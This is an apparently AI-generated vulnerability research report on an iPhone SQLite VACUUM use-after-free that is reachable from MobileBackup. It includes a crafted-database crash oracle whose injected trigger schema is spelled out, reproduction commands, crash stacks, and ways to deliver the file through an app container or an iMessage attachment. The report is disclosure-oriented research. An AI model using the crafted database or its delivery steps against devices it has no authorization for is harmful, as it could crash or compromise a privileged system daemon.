# 93 — MobileBackup SQLite VACUUM bug: device run (iPhone 16e, iOS 27.0 RC 24A435)

> **NOTICE — AI-GENERATED SECURITY RESEARCH.** Written by an autonomous agent; expect slop, re-verify.
> Authorized research on the owner's device and Apple's publicly-shipped firmware; coordinated-disclosure
> aim. Crash-oracle only: no payload, no persistence, no kread/kwrite. Device is the owner's iPhone 16e
> (`<UDID>`, iPhone17,5, iOS 27.0 RC 24A435). No existing doc was modified.
> Builds on `91_mobilebackup_145459.md` and `92_mobilebackup_sqlite_bug.md`.

Inputs / artifacts (all under `<repo>/amskiy/` and `amskiy/out_mb/`):

| artifact | what | sha256 / size |
|---|---|---|
| `amskiy/o1prep.db` | crafted SQLite crash oracle (20,480 B) | `770c5c3ac28d2a9e166af8d69c49621da1b75dfaea9ff88e001c8b58253b66ab` |
| `amskiy/poc_mb_sqlite.m` | device harness: mode `mbprep` (copies oracle into app container; never opens it with SQLite) + mode `mbselftest` (in-app libsqlite3 crash oracle) | — |
| `amskiy/out_mb/console.log` | earlier device `mbprep` run output (paths + sha256) | — |
| `amskiy/out_mb/local_receipts.txt` | local crash reproduction receipts | — |
| `amskiy/out_mb/o1harness_local_crash.ips` | macOS crash report for the oracle | EXC_BAD_ACCESS at `0x28` |
| `amskiy/out_mb/ios_poc_selftest_crash.ips` | **iOS 27.0 device** crash report for the in-app libsqlite3 self-test (`Poc`, PID 8010) | EXC_BAD_ACCESS at `0x28` |
| `amskiy/out_mb/selftest_console.log`, `kread_mb.log` | device self-test console / app log | libsqlite3 3.54.0 `8fa8248e…aapl`; SIGSEGV in `_sqlite3_db_copy_compact` |
| `amskiy/out_mb/syslog_usb.log` | device syslog capture (BackupAgent2/backupd/IMCore/imagent/ReportCrash) | — |
| `amskiy/out_mb/mb_run_usb.py` | MobileBackup2 client: spoofed host free-space + host filter keeping only `<bundle-id>` | — |
| `amskiy/out_mb/screen1.png`, `screen3.png`, `screen4.png` | device screenshots of the "Trust This Computer?" passcode prompt | 2532x1170 |
| `amskiy/out_mb/screen_msg1.png`, `screen_msg2.png` | device Messages conversation list at 17:45 (no self-send chat) | 1170x2532 |

Grades (project convention): **PROVEN** both-side instruction/data receipts for the exact claim;
**CONFIRMED** one-side receipt + a named string/symbol/config agreeing; **SHAPE** the shape fits but a
link cannot be proven from the artifacts; **REFUTED** the premise fails.

---

## 0. Verdict up front

| # | Question | Answer | Grade |
|---|---|---|---|
| 1 | Does the crafted DB reproduce locally? | **Yes.** `/usr/bin/sqlite3` `3.54.0 … 8fa8248e…aapl` and a C harness linked to `/usr/lib/libsqlite3.dylib` both SIGSEGV (exit 139) on `VACUUM "main" INTO` and on the Apple-private `_sqlite3_db_copy_compact(dst, db, 0)` entry that `MBSQLiteFileHandle compactSQLiteDatabaseAtPath:` calls. | **PROVEN** (local) |
| 2 | What is the crash site? | `VACUUM INTO` → `sqlite3_exec` → `sqlite3_step` → `sqlite3VdbeExec` → `sqlite3VdbeHalt` → `sqlite3RollbackAll` → `rtreeRollback` → `sqlite3_finalize` → `sqlite3VdbeReset` → `sqlite3VdbeHalt` → `sqlite3VdbeFreeCursorNN` → **EXC_BAD_ACCESS byte read at `0x28`** (far=40, ESR Translation fault). Matches upstream bug 28 (missing `sqlite3VtabRollback(db)` before closing the vacuum DB). | **PROVEN** (local `.ips` + upstream fix) |
| 3 | Is the oracle staged in a backed-up app container on the device? | **Yes.** `<bundle-id>` (Kread PoC) wrote `o1prep.db` to `Documents/o1prep.db` and `Library/Application Support/o1prep_lib.db`; both sha256 `770c5c3a…`, first 16 bytes `SQLite format 3\0`. `devicectl` lists `Documents/o1prep.db` (20 KB). | **PROVEN** (device log + container listing) |
| 4 | Did the iMessage path deliver the DB to the device? | **Mac send succeeded; device landing NOT observed.** Mac Messages account `<account-email>` created a chat with the owner's phone number `<phone>` (`any;-;<phone>`, chats 16→17) and shows outgoing file transfers named `o1prep.db` (`/private/tmp/o1prep.db`); a third send to `<account-email>` also succeeded. But the device's Messages app (launched via `devicectl`, screenshots `screen_msg1.png`/`screen_msg2.png` at 17:45) shows no new chat at the top (newest is `112` at 3:23 pm) and the device syslog has no incoming-message/attachment event. Same-account self-send apparently stayed on the Mac; delivery to the iPhone is **not confirmed**. | **CONFIRMED** (Mac send) / **REFUTED** (no device-side landing observed) |
| 5 | Does the device's local-backup engine run the vulnerable SQLite path? | **Yes.** Device syslog (`BackupAgent2`) shows `Compacting SQLite database at <private> to <private> (N bytes)` → `_sqlite3_db_copy_compact` → on failure `Copying SQLite database at <private> …` (`SQLITE_REPLACE_DATABASE` fallback) → `Finished copying SQLite database`. This is the exact `MBDriveBackupEngine _compactSQLiteDatabaseAtPath:` / `MBSQLiteFileHandle` path from doc 92. | **PROVEN** (device syslog) |
| 6 | Did the **device's own libsqlite3** crash on the crafted DB? | **Yes — PROVEN in an in-app self-test.** The harness app (`Poc`, PID 8010) loaded the device's `/usr/lib/libsqlite3.dylib` (`3.54.0`, source id `2026-04-09 12:25:13 8fa8248e…aapl`), opened `o1prep.db` READONLY, got `PRAGMA page_count rc=11`, and called the exported `_sqlite3_db_copy_compact` → **SIGSEGV (SIGSEGV: 11)**, crash report `Poc-2026-12-22-173824.ips` (`EXC_BAD_ACCESS KERN_INVALID_ADDRESS at 0x28`, same frame sequence as §1, `_sqlite3_db_copy_compact +324`). This is the app's process, not `BackupAgent2`; it proves the crash is reachable in iOS 27.0's actual `libsqlite3` with the same call. | **PROVEN** (device, in-app) |
| 7 | Did `backupd`/`BackupAgent2` crash on the crafted DB? | **PENDING — blocked on the per-session on-device passcode trust prompt** ("Trust This Computer? Enter passcode to trust this computer and start a backup."; `LocalAuthentication evaluatePolicy:1013`, 5-minute timeout, then `MBErrorDomain/208 Device locked`). The owner entered the passcode once (17:13:51→17:13:54) which let the first Wi-Fi run start; that run was aborted at 12% (405/34136 files uploaded; app-container DB not yet reached) when the transport switched from Wi-Fi to USB. Subsequent USB runs prompted again; prompts timed out at 17:25:15, 17:31:18, 17:38:12 and 17:44:57 without passcode entry. No BackupAgent2/backupd crash report yet. | **PENDING** |
| 8 | Was ACE reached? | **No.** Only the crash oracle exists (local + device libsqlite3). The fault is a fixed low-address read (`0x28`), not attacker-controlled data; turning the missing `sqlite3VtabRollback` state into control-flow hijack would require heap grooming not demonstrated here. | **SHAPE** |

**One sentence:** the crash oracle is reproduced locally and **on the device's own iOS 27.0 libsqlite3** (in-app self-test: SIGSEGV in `_sqlite3_db_copy_compact`, same `rtreeRollback → … → sqlite3VdbeFreeCursorNN` stack at `0x28`), staged in the app container and sent to the phone as an iMessage attachment, and the device's `BackupAgent2` is confirmed to run the `Compacting SQLite database → _sqlite3_db_copy_compact` path — but the `BackupAgent2` crash itself is gated by iOS's per-session on-device "Trust This Computer?" passcode prompt, which timed out before the app-container file was reached.

---

## 1. Local crash reproduction (PROVEN)

Commands / outputs saved verbatim in `amskiy/out_mb/local_receipts.txt`:

```
sqlite3 --version
3.54.0 2026-04-09 12:25:13 8fa8248e303219400c646a885e36dfc52eae33d83f4412e3f369b2be5373aapl (64-bit)
shasum -a 256 o1prep.db
770c5c3ac28d2a9e166af8d69c49621da1b75dfaea9ff88e001c8b58253b66ab

sqlite3 "file:/tmp/o1r1.db?mode=ro" "VACUUM \"main\" INTO '/tmp/o1r1_out.db';"   # rc=139

./o1harness /tmp/o1r2.db /tmp/o1r2_out.db
  open rc=0
  prepare page_count rc=11          # malformed database schema (tr)
  prepare freelist rc=0
  freelist step rc=100
  exec: VACUUM "main" INTO '/tmp/o1r2_out.db'      # rc=139

./dbcopy_test /tmp/o1r3.db /tmp/o1r3_out.db
  dlsym _sqlite3_db_copy_compact = 0x18c9d8050
  open rc=0
  rc=139                            # crash inside Apple's _sqlite3_db_copy_compact
```

`o1harness_local_crash.ips` (macOS 27.0 26A5368g, `libsqlite3.dylib` base `0x18c934000`):

```
exception: EXC_BAD_ACCESS (SIGSEGV) KERN_INVALID_ADDRESS at 0x0000000000000028
threadState.esr: "(Data Abort) byte read Translation fault"
threadState.far: 40 (0x28)
  sqlite3VdbeFreeCursorNN + 436   (imageOffset 826180)
  sqlite3VdbeHalt + 148
  sqlite3VdbeReset + 48
  sqlite3_finalize + 76
  rtreeRollback + 320             (imageOffset 1869912)
  sqlite3RollbackAll + 324
  sqlite3VdbeHalt + 2276
  sqlite3VdbeExec + 52280
  sqlite3_step + 1028
  sqlite3_exec + 1748
  main + 508
```

This is the rollback path of the injected trigger's R-Tree write: the `type='index'` schema row whose
`sql` is `CREATE TRIGGER … INSERT INTO r …` is executed by VACUUM's `execSql` (old 3-byte `"CRE"`/`"INS"`
check), the trigger fires during the table copy, and when the statement rolls back, `rtreeRollback` runs
against the vacuum DB's R-Tree state after the vacuum connection is closed — upstream commit
`da74593d5297…` / `d27609c273d5…` ("end the transactions of any virtual tables in the vacuum db before
closing it … UAF when the statement rolls back. Addresses anthropic-20261216 bug 28").

---

## 2. Device and harness setup

- Device: iPhone 16e (`iPhone17,5`), iOS 27.0 RC `24A435`, UDID `<UDID>`.
  `devicectl` reports `ProductVersion 27.0`, `BuildVersion 24A435`; reachable over USB (`ConnectionType: USB`
  in `pymobiledevice3 usbmux list`) and earlier over Wi-Fi (`<local-ip>`).
- Harness app: `<bundle-id>` ("Kread PoC"), built from `amskiy/poc_mb_sqlite.m` + `amskiy/o1prep.db`
  via `amskiy/run_mb.sh build/install/run`. Mode `mbprep` copies the oracle from the app bundle into the
  app's backed-up container and logs, without ever opening it with SQLite:

```
MBPREP-BEGIN mode=mbprep device 27.0 RC 24A435
MBPREP-FILE path=/var/mobile/Containers/Data/Application/<container-uuid>/Documents/o1prep.db size=20480
             sha256=770c5c3ac28d2a9e166af8d69c49621da1b75dfaea9ff88e001c8b58253b66ab
             first16=53514c69746520666f726d6174203300
MBPREP-FILE2 path=…/Library/Application Support/o1prep_lib.db size=20480 sha256=770c5c3a…
MBPREP-END ready for local backup
```

- `xcrun devicectl device info files … --domain-identifier <bundle-id> --subdirectory Documents`
  lists `o1prep.db` (20 KB, modified 22/12/2026 16:38). The container is an `AppDomain-<bundle-id>`
  domain, which is **not** in the 27.3.1 Messages denylist (doc 91).

---

## 3. PATH 1 — iMessage attachment to the owner's device

- Mac Messages has iMessage accounts; account `<account-uuid>` description is
  `E:<account-email>`. The device's own `PhoneNumber` from lockdown info is `<phone>`.
- Two sends via AppleScript (`send POSIX file "/tmp/o1prep.db" to participant "<phone>" of account id
  "<account-uuid>"`), both returned success. Before send there were 16 chats; after send there were 17 chats
  including `any;-;<phone>`. `file transfers` shows:

```
o1prep.db | dir=outgoing | Macintosh HD:private:tmp:o1prep.db
o1prep.db | dir=outgoing | Macintosh HD:private:tmp:o1prep.db
```

- Expected landing on iOS 27.0: `/var/mobile/Library/SMS/Attachments/…` (MediaDomain
  `Library/SMS/Attachments`), which on 27.0 is **not** denylisted (the 27.3.1 predicate adds
  `Library/SMS/{Attachments,Parts,StickerCache,Recents}`). Device-side confirmation of the file and its
  SQLite processing requires the backup scan/manifest to reach that domain; not yet observed because the
  backup did not complete past the passcode gate.
- **Device-side check (negative):** after the sends, Messages was launched on the device via
  `xcrun devicectl device process launch … com.apple.MobileSMS` and screenshotted (`screen_msg1.png`,
  `screen_msg2.png`, 17:45). The conversation list top is `112` at 3:23 pm; there is no chat with
  `<phone>` or `<account-email>` at the top and no unread badge. Device syslog
  (`syslog_usb.log`, which was streaming from 17:19:24 and covered the 17:20:59 and 17:45 sends) shows no
  incoming-message / attachment / file-transfer event in `imagent`/`IMCore`/`MobileSMS`. A third send to
  the Apple ID email (`SENT_EMAIL to …:<account-email>`) likewise did not appear on the device.
  So the Mac-side outgoing chat exists, but the device did not receive it (same-account self-send). This
  leaves PATH 1 unproven on this setup; a second phone or a different sender Apple ID would be needed.

---

## 4. PATH 2 — app-container backup (primary on 27.0/27.3.1)

### 4.1 Backup transport / disk-space workaround

A plain `Mobilebackup2Service.backup(full=True)` first failed with `MBErrorDomain/105`
`NotEnoughDiskSpaceError`: the device wanted `20,787,163,747` bytes free on the host while the Mac had
`15,508,221,952` free (5.28 GB short; device counts hardlinks/clones at full size). To avoid touching the
owner's disk, `out_mb/mb_run_usb.py` subclasses/monkey-patches `DeviceLink.get_free_disk_space` /
`purge_disk_space` to report a fake 60 GiB free and supplies a `filter_callback` that keeps only files whose
device/file name contains `<bundle-id>` (backup metadata files are always kept). Rejected payloads
are drained over the link and never stored, so host disk use stays tiny.

### 4.2 First (Wi-Fi) run — 17:13–17:17, before the transport switched to USB

- 17:13:51 `BackupAgent2` showed the passcode prompt; the owner entered the passcode at 17:13:54
  (`Device passcode prompt dismissed`). Backup proceeded.
- 17:14:06.285 syslog: `=scanning= Scanning domain AppDomain-<bundle-id>` … `Finished scanning domain
  AppDomain-<bundle-id>` (domain #69 of 1652 scanned domains; scan order is randomized).
- 17:15:02.627: `Prepared for backup in 40.308s`; `Starting to upload 34136 files of size 20.6 GB`.
- 17:15:02–17:17:01: 405 files uploaded (4 batches of 128; batch 3 alone was 2.64 GB, ~6.6 MB/s). The
  device logged the vulnerable path on other app DBs, e.g.:

```
17:15:03.159 BackupAgent2 <INFO>:  Compacting SQLite database at <private> to <private> (20480 bytes)
17:15:03.160 BackupAgent2 <ERROR>: _sqlite3_db_copy_compact failed at <private>: 14/0xe
17:15:03.160 BackupAgent2 <ERROR>: Failed to compact SQLite database at <private>: … MBErrorDomain Code=100
17:15:03.160 BackupAgent2 <INFO>:  Copying SQLite database at <private> to <private> (20480 bytes)
17:15:03.169 BackupAgent2 <DEBUG>: Copied SQLite file from <private> to <private>
17:15:03.169 BackupAgent2 <DEBUG>: Checkpointed copied SQLite file from <private> to <private>
17:15:03.169 BackupAgent2 <INFO>:  Finished copying SQLite database at <private> in 0.009s (20480 bytes)
```

  (That 20,480-byte DB was **not** our app's file: the host filter logged no `[KEEP]` for
  `<bundle-id>`; only 405 uploads were seen before the Wi-Fi link died. It demonstrates the
  `VACUUM INTO` → `SQLITE_REPLACE_DATABASE` fallback in `BackupAgent2`.)
- 17:17:01: the Wi-Fi connection terminated abruptly (`ConnectionTerminatedError`) because the device
  switched to USB (`usbmux list` showed `ConnectionType: USB`); the run stopped at 405/34136 files with
  `out_mb/mb_run_filter.log` showing `PROGRESS 12.0%`, `keep: 0`.

### 4.3 USB runs — gated by the on-device passcode trust prompt

Every new backup session over USB triggers `BackupAgent2` → `LocalAuthentication evaluatePolicy:1013`:

```
PROMPT_LOCAL_BACKUP_TITLE = "Trust This Computer?"
PROMPT_LOCAL_BACKUP_BODY  = "Enter passcode to trust this computer and start a backup."
```

Screenshots `out_mb/screen1.png` / `screen3.png` show the full-screen prompt on the iPhone. It times out
after ~5 minutes:

| attempt | started | prompt result |
|---|---|---|
| Wi-Fi #1 | 17:13:51 | owner entered passcode 17:13:54; backup ran (see §4.2) |
| USB #1 | 17:19:55 | `LAContext … cid:2 Timeout expired` at 17:25:15 → `Device locked (MBErrorDomain/208)` |
| USB #2 | 17:25:58 | `Timeout expired` at 17:31:18 → `Device locked (MBErrorDomain/208)` |
| USB #3 | 17:32:52 | `Timeout expired` at 17:38:12 → `Device locked (MBErrorDomain/208)` |
| USB #4 | 17:39:37 | `Timeout expired` at 17:44:57 → `Device locked (MBErrorDomain/208)` |

`devicectl device info lockState` reports `passcodeRequired: false, unlockedSinceBoot: true`, but the
backup-specific `LAContext` policy still requires the passcode sheet to be confirmed on the phone. The
owner was notified with `openchamber_notify` before USB #2 and USB #3.

---

## 5. Device crash receipts

### 5.1 PROVEN — device libsqlite3 crash in the in-app self-test (`Poc`, PID 8010)

Mode `mbselftest` added to `amskiy/poc_mb_sqlite.m` (same installed harness, no payload): it `dlopen`s
`/usr/lib/libsqlite3.dylib`, logs version/source id, copies the oracle to
`Documents/o1prep_selftest.db`, runs the exact `MBSQLiteFileHandle` sequence and calls the exported
`_sqlite3_db_copy_compact(dst, db, 0)`. Device console / `Documents/kread_mb.log`
(`out_mb/selftest_console.log`, `out_mb/kread_mb.log`):

```
MBSELF-BEGIN libsqlite3 version=3.54.0 sourceid=2026-04-09 12:25:13 8fa8248e303219400c646a885e36dfc52eae33d83f4412e3f369b2be5373aapl
MBSELF-SYMS open=0x1aee6a998 prepare=0x1aeebbda8 step=0x1aee98448 finalize=0x1aee808dc exec=0x1aee71f74 copy_compact=0x1aeefad3c
MBSELF-OPEN rc=0 db=0x10115f540
MBSELF-PREPARE page_count rc=11
MBSELF-PREPARE freelist rc=0
MBSELF-STEP freelist rc=100
MBSELF-CALL _sqlite3_db_copy_compact dst=/var/mobile/Containers/Data/Application/<uuid>/Documents/o1prep_selftest_out.db
MB! SIGNAL 11 (Segmentation fault: 11)
```

Device crash report pulled with `idevicecrashreport -u <UDID> -k -f Poc` →
`out_mb/ios_poc_selftest_crash.ips` (`Poc-2026-12-22-173824.ips`):

```
proc: Poc   pid: 8010   captureTime: 2026-12-22 17:38:24.4282 +0500
osVersion: iPhone OS 27.0 (24A435)
exception: EXC_BAD_ACCESS (SIGSEGV) KERN_INVALID_ADDRESS at 0x0000000000000028
usedImages[1]: libsqlite3.dylib /usr/lib/libsqlite3.dylib base 0x1aee6a000
  (file __TEXT vmaddr 0x19e29e000; slide 0x10bcc000; symbol addrs match console)
frames:
  0 libsqlite3 off 734240    (s_19e35126c = sqlite3VdbeFreeCursorNN; macOS +436)
  1 libsqlite3 off 92988     (s_19e2b4ab4 = sqlite3VdbeHalt)
  2 libsqlite3 off 92644     (s_19e2b49b4 = sqlite3VdbeReset)
  3 sqlite3_finalize +76
  4 libsqlite3 off 1619312   (s_19e42950c = rtreeRollback)
  5 libsqlite3 off 443620    (s_19e30a3a8 = sqlite3RollbackAll)
  6 libsqlite3 off 94192     (s_19e2b4ab4 = sqlite3VdbeHalt)
  7 libsqlite3 off 236532    (s_19e36f884 = sqlite3VdbeExec)
  8 sqlite3_step +956
  9 sqlite3_exec +372
 10 _sqlite3_db_copy_compact +324   (slid 0x1aeefad3c; matches console copy_compact)
 11 main +2276 (Poc)
```

The unsymbolicated libsqlite3 frames were mapped by file VA (`file_va = slid − 0x10bcc000`; e.g. frame 4
`0x1aeff5570 → 0x19e429570`, in function `s_19e42950c`; frame 10 `0x1aeefae80 → 0x19e32ed3c`, the
exported `__sqlite3_db_copy_compact`) and are the exact same stack as the local macOS `.ips` in §1. This
proves the iOS 27.0 libsqlite3 (same source id as 27.3/27.3.1) executes the injected trigger and crashes
on rollback in `rtreeRollback` with the missing `sqlite3VtabRollback` fix. It is an in-app crash, not the
`BackupAgent2`/`backupd` process.

### 5.2 PENDING — `BackupAgent2` crash in the local backup

No `backupd` or `BackupAgent2` crash report has appeared in `pymobiledevice3 crash ls` /
`idevicecrashreport` (baseline `crashlist_before.txt` has none). Once the passcode is entered and the USB
backup reaches `AppDomain-<bundle-id>` (or the Messages attachment domain on a follow-up incremental
backup), the expected receipt is a `BackupAgent2` `.ips` with the same stack as §5.1, plus syslog
`Compacting SQLite database at <private> (20480 bytes)`.

---

## 6. ACE assessment (what is controlled, what is not)

**What the attacker controls** (all from the single crafted DB):
- `sqlite_schema` rows, including `type='index', name='tr', tbl_name='t', rootpage=0` whose `sql` is
  `CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END`. `sqlite3InitCallback`
  accepts it (only checks `CR`/`cr` prefix, does not verify statement type matches `type`).
- VACUUM's `execSql` (`sqlite3RunVacuum`) replays the `sql` text of `type='index'` rows and only checks the
  first 3 bytes are `CRE`/`INS` (Apple's pre-Dec-19 code); the trigger is created in the vacuum DB.
- The copy step `INSERT INTO vacuum_db."t" SELECT * FROM main."t"` fires the trigger, which writes to the
  R-Tree vtab `r` whose `r_*` shadow tables were removed from the schema (`rootpage=2` set manually).
- The malformed schema/trigger/row content is arbitrary SQL the attacker chooses.

**What happens on rollback (upstream bug 28):** the vacuum DB is closed while the R-Tree virtual table has
joined the transaction. Upstream's fix `da74593d5297…` adds `sqlite3VtabRollback(db)` before
`sqlite3BtreeClose(pDb->pBt)`. Apple's 3.54.0 fork (source id `2026-04-09 …8fa8248e…aapl`, byte-identical
27.3→27.3.1) lacks that call (doc 92 §1.4). On rollback, `rtreeRollback` → `nodeBlobReset` →
`sqlite3_blob_close` → `sqlite3_finalize` walks a Vdbe cursor whose state was invalidated by the closed
vacuum DB; `sqlite3VdbeFreeCursorNN` faults.

**Observed fault is fixed, not attacker-directed:** the local crash (and the device self-test crash
`ios_poc_selftest_crash.ips`, same `EXC_BAD_ACCESS KERN_INVALID_ADDRESS at 0x28` and same frame sequence)
is a byte read at `0x28` (`far=40`, Translation fault), i.e. a NULL/dangling low address, not an
attacker-chosen address. The attacker cannot
directly set the fault address through the DB schema; getting from this crash to control-flow hijack would
require heap shaping so that the freed vtab/blob/VdbeCursor objects are reclaimed with attacker-controlled
content and a callback (`pModule->xClose`, `pVtab->pModule`, …) is steered — a multi-step heap-grooming
problem not demonstrated by the oracle. The upstream advisory phrase "may lead to arbitrary code execution"
fits this class of UAF, but this run only proves a deterministic crash oracle.

**Target context (if it were turned into ACE):** the local-backup path runs in `BackupAgent2` (device
syslog confirms PID 7988/7999 etc.), which carries 173 entitlements including
`com.apple.rootless.install`, `com.apple.private.mobileinstall.allowedSPI` (Install/Uninstall),
`com.apple.private.sandbox.profile = MobileBackup`, and home-relative read-write exceptions; `backupd`
carries `com.apple.security.temporary-exception.files.absolute-path.read-write = /var/`,
`com.apple.rootless.install`, `com.apple.private.InstallCoordination.allowed`,
`com.apple.private.MobileContainerManager.allowed`. Code execution in either would be a root-context
primitive. Note the 27.3.1 fix only denylists the five Messages folders in `backupd`/`BackupAgent2`; it
does not fix SQLite, and `AppDomain-*` remains allowed (doc 91/92).

**Not tested on device:** candidate #2 (surplus SQL text in `sqlite_schema.sql` + `_sqlite3_apple_unarchive`
`sqlite3_exec` on restore); would need a completed backup/restore round-trip.

---

## 7. Grades and limits

| Claim | Grade | Receipt |
|---|---|---|
| `o1prep.db` crashes Apple 3.54.0 `VACUUM INTO` and `_sqlite3_db_copy_compact` with SIGSEGV (139) | PROVEN | `local_receipts.txt`; CLI + C harness + dlsym `_sqlite3_db_copy_compact=0x18c9d8050` |
| Crash stack is `rtreeRollback → sqlite3_finalize → … → sqlite3VdbeFreeCursorNN` at far=0x28 | PROVEN | `o1harness_local_crash.ips` |
| Crafted DB staged in app container (`Documents/o1prep.db`, `Library/Application Support/o1prep_lib.db`) with matching sha256 | PROVEN | `kread_mb.log`, devicectl files listing |
| iMessage with `o1prep.db` sent to the owner's number; outgoing file transfers + new chat exist | CONFIRMED | AppleScript `file transfers`, chat list 16→17, chat id `any;-;<phone>` |
| File landed in device `Library/SMS/Attachments` | REFUTED (not observed) | device Messages UI screenshots show no new chat; no device syslog receipt |
| Device `BackupAgent2` runs `Compacting SQLite database` → `_sqlite3_db_copy_compact` → `SQLITE_REPLACE_DATABASE` fallback | PROVEN | `syslog_usb.log` 17:15:03 entries |
| Device iOS 27.0 libsqlite3 crashes on `o1prep.db` via `_sqlite3_db_copy_compact` (in-app `Poc`) | PROVEN | `ios_poc_selftest_crash.ips`; `selftest_console.log`; `kread_mb.log` |
| Device `BackupAgent2` crash on `o1prep.db` (backup context) | PENDING (passcode trust prompt timed out) | no `BackupAgent2` `.ips` yet |
| ACE reachability from this oracle | SHAPE (fixed-address crash; heap grooming not shown) | §6 |

**Limits.** (1) The `BackupAgent2` backup run is blocked by the on-device passcode trust sheet, which
requires physical owner interaction each backup session and times out in ~5 min; the report captures the
state at 17:45 +05. The in-app self-test (§5.1) is a crash in the sandboxed `Poc` process, not the
privileged backup daemon; it proves the library bug on iOS 27.0 but not the backup-context crash.
(2) PATH 1 delivery was not observed on the device (same-account self-send); a second phone or different
sender Apple ID was not available.
(2) The Wi-Fi run was aborted at 12% when the transport changed to USB; our app container domain was
scanned (#69) but its upload had not started (only 405/34136 files uploaded, no `[KEEP]`). (3) The
20,480-byte DB that failed `_sqlite3_db_copy_compact` with `14/0xe` at 17:15:03 was a different app's DB,
not ours (filter did not match it). (4) No jailbreak/settings changes were made; no messages were sent to
anyone other than the owner's own phone number.

---

## 8. Reproduce

```sh
# local
cd <repo>/amskiy/out_mb
cp ../o1prep.db /tmp/o1.db
/usr/bin/sqlite3 "file:/tmp/o1.db?mode=ro" "VACUUM \"main\" INTO '/tmp/o1_out.db';"   # rc=139
./o1harness /tmp/o1.db /tmp/o1_out.db                                                 # rc=139
./dbcopy_test /tmp/o1.db /tmp/o1_out.db                                               # rc=139

# device staging (already done)
cd <repo>/amskiy
./run_mb.sh run mbprep 10
# -> Documents/o1prep.db + Library/Application Support/o1prep_lib.db (sha256 770c5c3a…)

# device libsqlite3 self-test (crashes only the app; pulls Poc-*.ips)
./run_mb.sh build && xcrun devicectl device install app --device <UDID> out_mb/build/Poc.app
xcrun devicectl device process launch --console --terminate-existing --device <UDID> \
  -- <bundle-id> mbselftest
idevicecrashreport -u <UDID> -k -f Poc out_mb/crash_pull2

# device backup (USB; requires owner to enter iPhone passcode in the on-screen prompt)
P=<workdir>/pmd_new/venv/bin/python
$P out_mb/mb_run_usb.py out_mb/pymob2
# capture crash: idevicecrashreport -u <UDID> -k -f BackupAgent2 out_mb/crash_pull
```
